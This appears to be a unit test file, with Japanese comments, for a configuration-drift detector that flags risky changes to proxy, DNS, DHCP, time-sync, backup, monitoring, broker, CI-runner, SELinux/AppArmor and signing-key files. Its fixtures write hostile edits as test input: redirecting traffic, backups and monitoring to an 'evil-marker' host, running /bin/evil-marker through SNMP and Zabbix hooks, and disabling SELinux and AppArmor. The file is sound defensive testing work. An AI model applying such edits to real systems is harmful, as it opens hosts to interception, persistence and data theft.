                "http_access allow localnet\n"
                "password = synthetic-example\n")
            put(haproxy, "haproxy.cfg",
                "; changed\n"
                "frontend web\n    bind 127.0.0.1:8080\n")
            put(conf_d, "README.txt", "changed\n")
            self.assertEqual(check(baseline_path, root), [])
            put(squid, "squid.conf",
                "acl localnet src 192.0.2.0/24\n"
                "http_access allow all\n")
            put(haproxy, "haproxy.cfg",
                "frontend web\n    bind 127.0.0.1:8080\n"
                "backend evil-marker\n"
                "    server evil-marker 192.0.2.9:80\n")
            put(tinyproxy, "tinyproxy.conf",
                "Allow 0.0.0.0/0\n")
            findings = check(baseline_path, root)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-PROXY-CONFIG-NEW"])
            self.assertEqual(findings[0].count, 4)
            self.assertEqual(findings[0].verdict, "boundary")
            self.assertNotIn("evil", findings[0].summary)
            os.remove(main)
            put(haproxy, "haproxy.cfg",
                "frontend web\n    bind 127.0.0.1:8080\n")
            put(tinyproxy, "tinyproxy.conf",
                "Allow 127.0.0.1\n")
            self.assertEqual(check(baseline_path, root), [])
            self.assertEqual(
                check(baseline_path,
                      os.path.join(tmp, "absent")), [])
            os.mkfifo(os.path.join(conf_d, "fifo.conf"))
            findings = check(baseline_path, root)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-PROXY-CONFIG-UNKNOWN"])
            with open(baseline_path, "w",
                      encoding="utf-8") as f:
                json.dump({"known_sources": []}, f)
            self.assertEqual(check(baseline_path, root), [])
            for rule_id in (
                    "R-ORINA-PROXY-CONFIG-NEW",
                    "R-ORINA-PROXY-CONFIG-UNKNOWN"):
                self.assertIn(rule_id, orina_patrol.RULES)

    def test_dns_server_config_unregistered(self):
        # BIND の allow-recursion 拡大、Unbound の
        # forward-addr 追加、dnsmasq の address 書き換えは
        # boundary。登録済みだけ、コメント (#・;・//)、
        # TSIG等の資格情報を含む行、拾われない拡張子、
        # 減った分、登録が無い旧 baseline は沈黙する。
        # FIFO は UNKNOWN、名前・中身は所見へ残らない
        guardian = orina_patrol.guardian
        with tempfile.TemporaryDirectory() as tmp:
            root = os.path.join(tmp, "root")
            etc = os.path.join(root, "etc")
            bind = os.path.join(etc, "bind")
            unbound = os.path.join(etc, "unbound")
            dnsmasq_d = os.path.join(etc, "dnsmasq.d")
            for directory in (bind, unbound, dnsmasq_d):
                os.makedirs(directory)
            baseline_path = os.path.join(tmp, "baseline.json")
            def write_baseline(hashes):
                with open(baseline_path, "w",
                          encoding="utf-8") as f:
                    json.dump({"known_sources": [],
                               "known_fingerprints": [],
                               "known_dns_server_config":
                                   hashes}, f)
            def put(directory, name, text):
                path = os.path.join(directory, name)
                pathlib.Path(path).write_text(
                    text, encoding="utf-8")
                return path
            main = put(bind, "named.conf.options",
                       "options {\n"
                       "    allow-recursion { localhost; };\n"
                       "};\n")
            put(unbound, "unbound.conf",
                "server:\n"
                "    access-control: 127.0.0.0/8 allow\n")
            put(etc, "dnsmasq.conf",
                "listen-address=127.0.0.1\n")
            put(dnsmasq_d, "README.txt", "note\n")
            check = orina_patrol.check_dns_server_config
            write_baseline(
                guardian.dns_server_config_hashes(root))
            self.assertEqual(check(baseline_path, root), [])
            put(bind, "named.conf.options",
                "// changed\n"
                "options {\n"
                "    allow-recursion { localhost; };\n"
                "};\n"
                'key "tsig-example" { secret '
                '"synthetic-example"; };\n')
            put(unbound, "unbound.conf",
                "# changed\n"
                "server:\n"
                "    access-control: 127.0.0.0/8 allow\n")
            put(dnsmasq_d, "README.txt", "changed\n")
            self.assertEqual(check(baseline_path, root), [])
            put(bind, "named.conf.options",
                "options {\n"
                "    allow-recursion { any; };\n"
                "};\n")
            put(unbound, "unbound.conf",
                "server:\n"
                "    access-control: 127.0.0.0/8 allow\n"
                "forward-zone:\n"
                '    name: "evil-marker"\n'
                "    forward-addr: 192.0.2.9\n")
            put(etc, "dnsmasq.conf",
                "listen-address=127.0.0.1\n"
                "address=/evil-marker/192.0.2.9\n")
            findings = check(baseline_path, root)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-DNS-SERVER-CONFIG-NEW"])
            self.assertEqual(findings[0].count, 5)
            self.assertEqual(findings[0].verdict, "boundary")
            self.assertNotIn("evil", findings[0].summary)
            os.remove(main)
            put(unbound, "unbound.conf",
                "server:\n"
                "    access-control: 127.0.0.0/8 allow\n")
            put(etc, "dnsmasq.conf",
                "listen-address=127.0.0.1\n")
            self.assertEqual(check(baseline_path, root), [])
            self.assertEqual(
                check(baseline_path,
                      os.path.join(tmp, "absent")), [])
            os.mkfifo(os.path.join(dnsmasq_d, "fifo.conf"))
            findings = check(baseline_path, root)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-DNS-SERVER-CONFIG-UNKNOWN"])
            with open(baseline_path, "w",
                      encoding="utf-8") as f:
                json.dump({"known_sources": []}, f)
            self.assertEqual(check(baseline_path, root), [])
            for rule_id in (
                    "R-ORINA-DNS-SERVER-CONFIG-NEW",
                    "R-ORINA-DNS-SERVER-CONFIG-UNKNOWN"):
                self.assertIn(rule_id, orina_patrol.RULES)

    def test_dhcp_server_config_unregistered(self):
        # ISC DHCP の option routers 書き換え・
        # domain-name-servers/filename 追加、Kea の
        # hooks-libraries 追加は boundary。登録済みだけ、
        # コメント (#・//)、OMAPI等の資格情報を含む行、
        # 拾われない拡張子、減った分、登録が無い旧
        # baseline は沈黙する。FIFO は UNKNOWN、
        # 名前・中身は所見へ残らない
        guardian = orina_patrol.guardian
        with tempfile.TemporaryDirectory() as tmp:
            root = os.path.join(tmp, "root")
            etc = os.path.join(root, "etc")
            dhcp = os.path.join(etc, "dhcp")
            kea = os.path.join(etc, "kea")
            conf_d = os.path.join(dhcp, "dhcpd.conf.d")
            for directory in (dhcp, kea, conf_d):
                os.makedirs(directory)
            baseline_path = os.path.join(tmp, "baseline.json")
            def write_baseline(hashes):
                with open(baseline_path, "w",
                          encoding="utf-8") as f:
                    json.dump({"known_sources": [],
                               "known_fingerprints": [],
                               "known_dhcp_server_config":
                                   hashes}, f)
            def put(directory, name, text):
                path = os.path.join(directory, name)
                pathlib.Path(path).write_text(
                    text, encoding="utf-8")
                return path
            main = put(dhcp, "dhcpd.conf",
                       "subnet 192.0.2.0 netmask "
                       "255.255.255.0 {\n"
                       "    option routers 192.0.2.1;\n"
                       "}\n")
            put(kea, "kea-dhcp4.conf",
                '{ "Dhcp4": {\n'
                '    "interfaces-config": '
                '{ "interfaces": [ "eth0" ] }\n'
                "} }\n")
            put(conf_d, "README.txt", "note\n")
            check = orina_patrol.check_dhcp_server_config
            write_baseline(
                guardian.dhcp_server_config_hashes(root))
            self.assertEqual(check(baseline_path, root), [])
            put(dhcp, "dhcpd.conf",
                "# changed\n"
                "subnet 192.0.2.0 netmask "
                "255.255.255.0 {\n"
                "    option routers 192.0.2.1;\n"
                "}\n"
                'key omapi-example { secret '
                '"synthetic-example"; };\n')
            put(kea, "kea-dhcp4.conf",
                "// changed\n"
                '{ "Dhcp4": {\n'
                '    "interfaces-config": '
                '{ "interfaces": [ "eth0" ] }\n'
                "} }\n")
            put(conf_d, "README.txt", "changed\n")
            self.assertEqual(check(baseline_path, root), [])
            put(dhcp, "dhcpd.conf",
                "subnet 192.0.2.0 netmask "
                "255.255.255.0 {\n"
                "    option routers 192.0.2.9;\n"
                "}\n"
                "option domain-name-servers "
                "evil-marker;\n"
                'filename "evil-marker";\n')
            put(kea, "kea-dhcp4.conf",
                '{ "Dhcp4": {\n'
                '    "interfaces-config": '
                '{ "interfaces": [ "eth0" ] }\n'
                "} }\n"
                '"hooks-libraries": [ { "library": '
                '"evil-marker.so" } ]\n')
            findings = check(baseline_path, root)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-DHCP-SERVER-CONFIG-NEW"])
            self.assertEqual(findings[0].count, 4)
            self.assertEqual(findings[0].verdict, "boundary")
            self.assertNotIn("evil", findings[0].summary)
            os.remove(main)
            put(kea, "kea-dhcp4.conf",
                '{ "Dhcp4": {\n'
                '    "interfaces-config": '
                '{ "interfaces": [ "eth0" ] }\n'
                "} }\n")
            self.assertEqual(check(baseline_path, root), [])
            self.assertEqual(
                check(baseline_path,
                      os.path.join(tmp, "absent")), [])
            os.mkfifo(os.path.join(conf_d, "fifo.conf"))
            findings = check(baseline_path, root)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-DHCP-SERVER-CONFIG-UNKNOWN"])
            with open(baseline_path, "w",
                      encoding="utf-8") as f:
                json.dump({"known_sources": []}, f)
            self.assertEqual(check(baseline_path, root), [])
            for rule_id in (
                    "R-ORINA-DHCP-SERVER-CONFIG-NEW",
                    "R-ORINA-DHCP-SERVER-CONFIG-UNKNOWN"):
                self.assertIn(rule_id, orina_patrol.RULES)


    def test_time_sync_config_unregistered(self):
        # chrony の pool 書き換え・allow 追加・makestep
        # 追加、timesyncd の NTP 追加は boundary。登録済み
        # だけ、コメント (#・;)、鍵ファイル指定等の資格
        # 情報を含む行、拾われない拡張子、減った分、登録が
        # 無い旧 baseline は沈黙する。FIFO は UNKNOWN、
        # 名前・中身は所見へ残らない
        guardian = orina_patrol.guardian
        with tempfile.TemporaryDirectory() as tmp:
            root = os.path.join(tmp, "root")
            etc = os.path.join(root, "etc")
            chrony = os.path.join(etc, "chrony")
            conf_d = os.path.join(chrony, "conf.d")
            systemd = os.path.join(etc, "systemd")
            for directory in (chrony, conf_d, systemd):
                os.makedirs(directory)
            baseline_path = os.path.join(tmp, "baseline.json")
            def write_baseline(hashes):
                with open(baseline_path, "w",
                          encoding="utf-8") as f:
                    json.dump({"known_sources": [],
                               "known_fingerprints": [],
                               "known_time_sync_config":
                                   hashes}, f)
            def put(directory, name, text):
                path = os.path.join(directory, name)
                pathlib.Path(path).write_text(
                    text, encoding="utf-8")
                return path
            main = put(chrony, "chrony.conf",
                       "pool 192.0.2.10 iburst\n"
                       "driftfile /var/lib/chrony/drift\n")
            put(systemd, "timesyncd.conf",
                "[Time]\nFallbackNTP=192.0.2.20\n")
            put(conf_d, "README.txt", "note\n")
            check = orina_patrol.check_time_sync_config
            write_baseline(
                guardian.time_sync_config_hashes(root))
            self.assertEqual(check(baseline_path, root), [])
            put(chrony, "chrony.conf",
                "# changed\n; changed\n"
                "pool 192.0.2.10 iburst\n"
                "driftfile /var/lib/chrony/drift\n"
                "keyfile /etc/chrony/chrony.keys\n"
                "commandkey 1\n")
            put(conf_d, "README.txt", "changed\n")
            self.assertEqual(check(baseline_path, root), [])
            put(chrony, "chrony.conf",
                "pool evil-marker iburst\n"
                "driftfile /var/lib/chrony/drift\n"
                "allow 192.0.2.0/24\n"
                "makestep 1.0 -1\n")
            put(systemd, "timesyncd.conf",
                "[Time]\nFallbackNTP=192.0.2.20\n"
                "NTP=evil-marker\n")
            findings = check(baseline_path, root)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-TIME-SYNC-CONFIG-NEW"])
            self.assertEqual(findings[0].count, 4)
            self.assertEqual(findings[0].verdict, "boundary")
            self.assertNotIn("evil", findings[0].summary)
            os.remove(main)
            put(systemd, "timesyncd.conf",
                "[Time]\nFallbackNTP=192.0.2.20\n")
            self.assertEqual(check(baseline_path, root), [])
            self.assertEqual(
                check(baseline_path,
                      os.path.join(tmp, "absent")), [])
            os.mkfifo(os.path.join(conf_d, "fifo.conf"))
            findings = check(baseline_path, root)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-TIME-SYNC-CONFIG-UNKNOWN"])
            with open(baseline_path, "w",
                      encoding="utf-8") as f:
                json.dump({"known_sources": []}, f)
            self.assertEqual(check(baseline_path, root), [])
            for rule_id in (
                    "R-ORINA-TIME-SYNC-CONFIG-NEW",
                    "R-ORINA-TIME-SYNC-CONFIG-UNKNOWN"):
                self.assertIn(rule_id, orina_patrol.RULES)

    def test_backup_config_unregistered(self):
        # borgmatic の保存先書き換え・実行フック追加、
        # rclone のリモート追加は boundary。登録済みだけ、
        # コメント (#・;)、パスフレーズ等の資格情報を含む
        # 行、拾われない拡張子、減った分、登録が無い旧
        # baseline は沈黙する。FIFO は UNKNOWN、名前・
        # 中身は所見へ残らない
        guardian = orina_patrol.guardian
        with tempfile.TemporaryDirectory() as tmp:
            root = os.path.join(tmp, "root")
            etc = os.path.join(root, "etc")
            borgmatic = os.path.join(etc, "borgmatic")
            borgmatic_d = os.path.join(etc, "borgmatic.d")
            for directory in (borgmatic, borgmatic_d):
                os.makedirs(directory)
            baseline_path = os.path.join(tmp, "baseline.json")
            def write_baseline(hashes):
                with open(baseline_path, "w",
                          encoding="utf-8") as f:
                    json.dump({"known_sources": [],
                               "known_fingerprints": [],
                               "known_backup_config":
                                   hashes}, f)
            def put(directory, name, text):
                path = os.path.join(directory, name)
                pathlib.Path(path).write_text(
                    text, encoding="utf-8")
                return path
            main = put(borgmatic, "config.yaml",
                       "repositories:\n"
                       "    - path: ssh://backup.example/repo\n")
            put(etc, "rclone.conf",
                "[remote]\ntype = s3\n")
            put(borgmatic_d, "README.txt", "note\n")
            check = orina_patrol.check_backup_config
            write_baseline(
                guardian.backup_config_hashes(root))
            self.assertEqual(check(baseline_path, root), [])
            put(borgmatic, "config.yaml",
                "# changed\n; changed\n"
                "repositories:\n"
                "    - path: ssh://backup.example/repo\n"
                "encryption_passphrase: hunter2\n")
            put(borgmatic_d, "README.txt", "changed\n")
            self.assertEqual(check(baseline_path, root), [])
            put(borgmatic, "config.yaml",
                "repositories:\n"
                "    - path: ssh://evil-marker/repo\n"
                "before_backup:\n"
                "    - evil-marker-hook\n")
            put(etc, "rclone.conf",
                "[remote]\ntype = s3\n"
                "[evil-marker]\ntype = sftp\n")
            findings = check(baseline_path, root)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-BACKUP-CONFIG-NEW"])
            self.assertEqual(findings[0].count, 5)
            self.assertEqual(findings[0].verdict, "boundary")
            self.assertNotIn("evil", findings[0].summary)
            os.remove(main)
            put(etc, "rclone.conf",
                "[remote]\ntype = s3\n")
            self.assertEqual(check(baseline_path, root), [])
            self.assertEqual(
                check(baseline_path,
                      os.path.join(tmp, "absent")), [])
            os.mkfifo(os.path.join(borgmatic_d, "fifo.yaml"))
            findings = check(baseline_path, root)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-BACKUP-CONFIG-UNKNOWN"])
            with open(baseline_path, "w",
                      encoding="utf-8") as f:
                json.dump({"known_sources": []}, f)
            self.assertEqual(check(baseline_path, root), [])
            for rule_id in (
                    "R-ORINA-BACKUP-CONFIG-NEW",
                    "R-ORINA-BACKUP-CONFIG-UNKNOWN"):
                self.assertIn(rule_id, orina_patrol.RULES)

    def test_monitoring_config_unregistered(self):
        # snmpd の extend 追加・agentaddress 書き換え、
        # Zabbix の ServerActive/UserParameter 追加は
        # boundary。登録済みだけ、コメント (#・;)、
        # community 等の資格情報を含む行、拾われない
        # 拡張子、減った分、登録が無い旧 baseline は
        # 沈黙する。FIFO は UNKNOWN、名前・中身は
        # 所見へ残らない
        guardian = orina_patrol.guardian
        with tempfile.TemporaryDirectory() as tmp:
            root = os.path.join(tmp, "root")
            etc = os.path.join(root, "etc")
            snmp = os.path.join(etc, "snmp")
            zabbix_d = os.path.join(
                etc, "zabbix", "zabbix_agentd.d")
            for directory in (snmp, zabbix_d):
                os.makedirs(directory)
            baseline_path = os.path.join(tmp, "baseline.json")
            def write_baseline(hashes):
                with open(baseline_path, "w",
                          encoding="utf-8") as f:
                    json.dump({"known_sources": [],
                               "known_fingerprints": [],
                               "known_monitoring_config":
                                   hashes}, f)
            def put(directory, name, text):
                path = os.path.join(directory, name)
                pathlib.Path(path).write_text(
                    text, encoding="utf-8")
                return path
            main = put(snmp, "snmpd.conf",
                       "agentaddress udp:127.0.0.1:161\n")
            put(os.path.join(etc, "zabbix"),
                "zabbix_agentd.conf",
                "Server=127.0.0.1\n")
            put(zabbix_d, "README.txt", "note\n")
            check = orina_patrol.check_monitoring_config
            write_baseline(
                guardian.monitoring_config_hashes(root))
            self.assertEqual(check(baseline_path, root), [])
            put(snmp, "snmpd.conf",
                "# changed\n; changed\n"
                "agentaddress udp:127.0.0.1:161\n"
                "rocommunity hunter2\n")
            put(zabbix_d, "README.txt", "changed\n")
            self.assertEqual(check(baseline_path, root), [])
            put(snmp, "snmpd.conf",
                "agentaddress udp:161\n"
                "extend evil-marker /bin/evil-marker\n")
            put(os.path.join(etc, "zabbix"),
                "zabbix_agentd.conf",
                "Server=127.0.0.1\n"
                "ServerActive=evil-marker.example\n"
                "UserParameter=evil.marker,/bin/evil-marker\n")
            findings = check(baseline_path, root)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-MONITORING-CONFIG-NEW"])
            self.assertEqual(findings[0].count, 4)
            self.assertEqual(findings[0].verdict, "boundary")
            self.assertNotIn("evil", findings[0].summary)
            os.remove(main)
            put(os.path.join(etc, "zabbix"),
                "zabbix_agentd.conf",
                "Server=127.0.0.1\n")
            self.assertEqual(check(baseline_path, root), [])
            self.assertEqual(
                check(baseline_path,
                      os.path.join(tmp, "absent")), [])
            os.mkfifo(os.path.join(zabbix_d, "fifo.conf"))
            findings = check(baseline_path, root)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-MONITORING-CONFIG-UNKNOWN"])
            with open(baseline_path, "w",
                      encoding="utf-8") as f:
                json.dump({"known_sources": []}, f)
            self.assertEqual(check(baseline_path, root), [])
            for rule_id in (
                    "R-ORINA-MONITORING-CONFIG-NEW",
                    "R-ORINA-MONITORING-CONFIG-UNKNOWN"):
                self.assertIn(rule_id, orina_patrol.RULES)

    def test_message_broker_config_unregistered(self):
        # Mosquitto の allow_anonymous 有効化・listener 追加、
        # RabbitMQ の loopback_users 緩和、Kafka の
        # authorizer 追加は boundary。登録済みだけ、
        # コメント (#・;)、パスワード等の資格情報を含む行、
        # 拾われない拡張子、減った分、登録が無い旧
        # baseline は沈黙する。FIFO は UNKNOWN、名前・
        # 中身は所見へ残らない
        guardian = orina_patrol.guardian
        with tempfile.TemporaryDirectory() as tmp:
            root = os.path.join(tmp, "root")
            etc = os.path.join(root, "etc")
            mosquitto = os.path.join(etc, "mosquitto")
            conf_d = os.path.join(mosquitto, "conf.d")
            rabbit = os.path.join(etc, "rabbitmq")
            for directory in (conf_d, rabbit):
                os.makedirs(directory)
            baseline_path = os.path.join(tmp, "baseline.json")
            def write_baseline(hashes):
                with open(baseline_path, "w",
                          encoding="utf-8") as f:
                    json.dump({"known_sources": [],
                               "known_fingerprints": [],
                               "known_message_broker_config":
                                   hashes}, f)
            def put(directory, name, text):
                path = os.path.join(directory, name)
                pathlib.Path(path).write_text(
                    text, encoding="utf-8")
                return path
            main = put(mosquitto, "mosquitto.conf",
                       "listener 1883 127.0.0.1\n"
                       "allow_anonymous false\n")
            put(rabbit, "rabbitmq.conf",
                "listeners.tcp.local = 127.0.0.1:5672\n")
            put(conf_d, "README.txt", "note\n")
            check = orina_patrol.check_message_broker_config
            write_baseline(
                guardian.message_broker_config_hashes(root))
            self.assertEqual(check(baseline_path, root), [])
            put(mosquitto, "mosquitto.conf",
                "# changed\n; changed\n"
                "listener 1883 127.0.0.1\n"
                "allow_anonymous false\n"
                "password_file /etc/mosquitto/passwd\n")
            put(conf_d, "README.txt", "changed\n")
            self.assertEqual(check(baseline_path, root), [])
            put(mosquitto, "mosquitto.conf",
                "listener 1883\n"
                "allow_anonymous true\n")
            put(rabbit, "rabbitmq.conf",
                "listeners.tcp.local = 127.0.0.1:5672\n"
                "loopback_users = none\n")
            findings = check(baseline_path, root)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-MESSAGE-BROKER-CONFIG-NEW"])
            self.assertEqual(findings[0].count, 3)
            self.assertEqual(findings[0].verdict, "boundary")
            self.assertNotIn("anonymous",
                             findings[0].summary)
            os.remove(main)
            put(rabbit, "rabbitmq.conf",
                "listeners.tcp.local = 127.0.0.1:5672\n")
            self.assertEqual(check(baseline_path, root), [])
            self.assertEqual(
                check(baseline_path,
                      os.path.join(tmp, "absent")), [])
            os.mkfifo(os.path.join(conf_d, "fifo.conf"))
            findings = check(baseline_path, root)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-MESSAGE-BROKER-CONFIG-UNKNOWN"])
            with open(baseline_path, "w",
                      encoding="utf-8") as f:
                json.dump({"known_sources": []}, f)
            self.assertEqual(check(baseline_path, root), [])
            for rule_id in (
                    "R-ORINA-MESSAGE-BROKER-CONFIG-NEW",
                    "R-ORINA-MESSAGE-BROKER-CONFIG-UNKNOWN"):
                self.assertIn(rule_id, orina_patrol.RULES)

    def test_ci_runner_config_unregistered(self):
        # GitLab Runner の executor 書き換え・privileged
        # 有効化、Buildkite の hooks-path 追加は boundary。
        # 登録済みだけ、コメント (#・;)、トークン等の資格
        # 情報を含む行、拾われない拡張子、減った分、登録が
        # 無い旧 baseline は沈黙する。FIFO は UNKNOWN、
        # 名前・中身は所見へ残らない
        guardian = orina_patrol.guardian
        with tempfile.TemporaryDirectory() as tmp:
            root = os.path.join(tmp, "root")
            etc = os.path.join(root, "etc")
            gitlab = os.path.join(etc, "gitlab-runner")
            buildkite = os.path.join(etc, "buildkite-agent")
            hooks = os.path.join(buildkite, "hooks")
            for directory in (gitlab, hooks):
                os.makedirs(directory)
            baseline_path = os.path.join(tmp, "baseline.json")
            def write_baseline(hashes):
                with open(baseline_path, "w",
                          encoding="utf-8") as f:
                    json.dump({"known_sources": [],
                               "known_fingerprints": [],
                               "known_ci_runner_config":
                                   hashes}, f)
            def put(directory, name, text):
                path = os.path.join(directory, name)
                pathlib.Path(path).write_text(
                    text, encoding="utf-8")
                return path
            main = put(gitlab, "config.toml",
                       'executor = "shell"\n'
                       "privileged = false\n")
            put(buildkite, "buildkite-agent.cfg",
                'tags="queue=default"\n')
            put(hooks, "README.txt", "note\n")
            check = orina_patrol.check_ci_runner_config
            write_baseline(
                guardian.ci_runner_config_hashes(root))
            self.assertEqual(check(baseline_path, root), [])
            put(gitlab, "config.toml",
                "# changed\n; changed\n"
                'executor = "shell"\n'
                "privileged = false\n"
                'token = "example"\n')
            put(hooks, "README.txt", "changed\n")
            self.assertEqual(check(baseline_path, root), [])
            put(gitlab, "config.toml",
                'executor = "docker"\n'
                "privileged = true\n")
            put(buildkite, "buildkite-agent.cfg",
                'tags="queue=default"\n'
                'hooks-path="/etc/buildkite-agent/hooks"\n')
            findings = check(baseline_path, root)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-CI-RUNNER-CONFIG-NEW"])
            self.assertEqual(findings[0].count, 3)
            self.assertEqual(findings[0].verdict, "boundary")
            self.assertNotIn("privileged",
                             findings[0].summary)
            os.remove(main)
            put(buildkite, "buildkite-agent.cfg",
                'tags="queue=default"\n')
            self.assertEqual(check(baseline_path, root), [])
            self.assertEqual(
                check(baseline_path,
                      os.path.join(tmp, "absent")), [])
            os.mkfifo(os.path.join(hooks, "fifo.sh"))
            findings = check(baseline_path, root)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-CI-RUNNER-CONFIG-UNKNOWN"])
            with open(baseline_path, "w",
                      encoding="utf-8") as f:
                json.dump({"known_sources": []}, f)
            self.assertEqual(check(baseline_path, root), [])
            for rule_id in (
                    "R-ORINA-CI-RUNNER-CONFIG-NEW",
                    "R-ORINA-CI-RUNNER-CONFIG-UNKNOWN"):
                self.assertIn(rule_id, orina_patrol.RULES)

    def test_mac_policy_config_unregistered(self):
        # SELinux の permissive 化、AppArmor プロファイル
        # 緩和、disable/ リンク追加による無効化は boundary。
        # 登録済みだけ、コメント (#・;)、資格情報を含む行、
        # 減った分、登録が無い旧 baseline は沈黙する。
        # FIFO は UNKNOWN、名前・中身は所見へ残らない
        guardian = orina_patrol.guardian
        with tempfile.TemporaryDirectory() as tmp:
            root = os.path.join(tmp, "root")
            etc = os.path.join(root, "etc")
            selinux = os.path.join(etc, "selinux")
            apparmor = os.path.join(etc, "apparmor.d")
            disable = os.path.join(apparmor, "disable")
            for directory in (selinux, disable):
                os.makedirs(directory)
            baseline_path = os.path.join(tmp, "baseline.json")
            def write_baseline(hashes):
                with open(baseline_path, "w",
                          encoding="utf-8") as f:
                    json.dump({"known_sources": [],
                               "known_fingerprints": [],
                               "known_mac_policy_config":
                                   hashes}, f)
            def put(directory, name, text):
                path = os.path.join(directory, name)
                pathlib.Path(path).write_text(
                    text, encoding="utf-8")
                return path
            main = put(selinux, "config",
                       "SELINUX=enforcing\n"
                       "SELINUXTYPE=targeted\n")
            put(apparmor, "usr.bin.example",
                "profile example {\n  deny /etc/shadow r,\n}\n")
            check = orina_patrol.check_mac_policy_config
            write_baseline(
                guardian.mac_policy_config_hashes(root))
            self.assertEqual(check(baseline_path, root), [])
            put(selinux, "config",
                "# changed\n; changed\n"
                "SELINUX=enforcing\n"
                "SELINUXTYPE=targeted\n"
                'token = "example"\n')
            self.assertEqual(check(baseline_path, root), [])
            put(selinux, "config",
                "SELINUX=permissive\n"
                "SELINUXTYPE=targeted\n")
            put(apparmor, "usr.bin.example",
                "profile example {\n  /etc/shadow r,\n}\n")
            os.symlink("../usr.bin.example",
                       os.path.join(disable,
                                    "usr.bin.example"))
            findings = check(baseline_path, root)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-MAC-POLICY-CONFIG-NEW"])
            # permissive 化1件+緩和1件+disable リンク先の
            # 有効行3件
            self.assertEqual(findings[0].count, 5)
            self.assertEqual(findings[0].verdict, "boundary")
            self.assertNotIn("permissive",
                             findings[0].summary)
            os.remove(main)
            os.remove(os.path.join(disable,
                                   "usr.bin.example"))
            put(apparmor, "usr.bin.example",
                "profile example {\n  deny /etc/shadow r,\n}\n")
            self.assertEqual(check(baseline_path, root), [])
            self.assertEqual(
                check(baseline_path,
                      os.path.join(tmp, "absent")), [])
            os.mkfifo(os.path.join(apparmor, "fifo-profile"))
            findings = check(baseline_path, root)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-MAC-POLICY-CONFIG-UNKNOWN"])
            with open(baseline_path, "w",
                      encoding="utf-8") as f:
                json.dump({"known_sources": []}, f)
            self.assertEqual(check(baseline_path, root), [])
            for rule_id in (
                    "R-ORINA-MAC-POLICY-CONFIG-NEW",
                    "R-ORINA-MAC-POLICY-CONFIG-UNKNOWN"):
                self.assertIn(rule_id, orina_patrol.RULES)

    def test_package_signing_keys_unregistered(self):
        # 署名鍵の追加・差し替えは boundary。登録済みだけ、
        # 拾われない拡張子、減った分、登録が無い旧 baseline
        # は沈黙する。FIFO は UNKNOWN、名前・中身は所見へ
        # 残らない
        guardian = orina_patrol.guardian
        with tempfile.TemporaryDirectory() as tmp:
            root = os.path.join(tmp, "root")
            apt = os.path.join(root, "etc", "apt",
                               "trusted.gpg.d")
            keyrings = os.path.join(root, "etc", "apt",
                                    "keyrings")
            rpm = os.path.join(root, "etc", "pki", "rpm-gpg")
            for directory in (apt, keyrings, rpm):
                os.makedirs(directory)
            baseline_path = os.path.join(tmp, "baseline.json")
            def write_baseline(hashes):
                with open(baseline_path, "w",
                          encoding="utf-8") as f:
                    json.dump({"known_sources": [],
                               "known_fingerprints": [],
                               "known_package_signing_keys":
                                   hashes}, f)
            def put(directory, name, data):
                path = os.path.join(directory, name)
                pathlib.Path(path).write_bytes(data)
                return path
            main = put(apt, "vendor.gpg", b"key-material-a")
            put(rpm, "RPM-GPG-KEY-example", b"key-material-b")
            check = orina_patrol.check_package_signing_keys
            write_baseline(
                guardian.package_signing_key_hashes(root))
            self.assertEqual(check(baseline_path, root), [])
            put(apt, "vendor.gpg.dpkg-old", b"key-material-x")
            self.assertEqual(check(baseline_path, root), [])
            put(apt, "vendor.gpg", b"key-material-replaced")
            put(keyrings, "extra.asc", b"key-material-c")
            findings = check(baseline_path, root)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-PACKAGE-SIGNING-KEYS-NEW"])
            self.assertEqual(findings[0].count, 2)
            self.assertEqual(findings[0].verdict, "boundary")
            self.assertNotIn("vendor", findings[0].summary)
            self.assertNotIn("key-material",
                             findings[0].summary)
            os.remove(main)
            os.remove(os.path.join(keyrings, "extra.asc"))
            self.assertEqual(check(baseline_path, root), [])
            self.assertEqual(
                check(baseline_path,
                      os.path.join(tmp, "absent")), [])
            os.mkfifo(os.path.join(apt, "fifo.gpg"))
            findings = check(baseline_path, root)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-PACKAGE-SIGNING-KEYS-UNKNOWN"])
            with open(baseline_path, "w",
                      encoding="utf-8") as f:
                json.dump({"known_sources": []}, f)
            self.assertEqual(check(baseline_path, root), [])
            for rule_id in (
                    "R-ORINA-PACKAGE-SIGNING-KEYS-NEW",
                    "R-ORINA-PACKAGE-SIGNING-KEYS-UNKNOWN"):
                self.assertIn(rule_id, orina_patrol.RULES)

    def test_account_defaults_unregistered(self):
        # login.defs の緩和と skel への起動ファイル・
        # authorized_keys 追加は boundary。登録済みだけ、
        # コメント、資格情報を含む行、減った分、登録が
        # 無い旧 baseline は沈黙する。FIFO は UNKNOWN、
        # 名前・中身は所見へ残らない
        guardian = orina_patrol.guardian
        with tempfile.TemporaryDirectory() as tmp:
            root = os.path.join(tmp, "root")
            etc = os.path.join(root, "etc")
            skel = os.path.join(etc, "skel")
            os.makedirs(skel)
            baseline_path = os.path.join(tmp, "baseline.json")
            def write_baseline(hashes):
                with open(baseline_path, "w",
                          encoding="utf-8") as f:
                    json.dump({"known_sources": [],
                               "known_fingerprints": [],
                               "known_account_defaults":
                                   hashes}, f)
            def put(directory, name, text):
                path = os.path.join(directory, name)
                os.makedirs(os.path.dirname(path),
                            exist_ok=True)
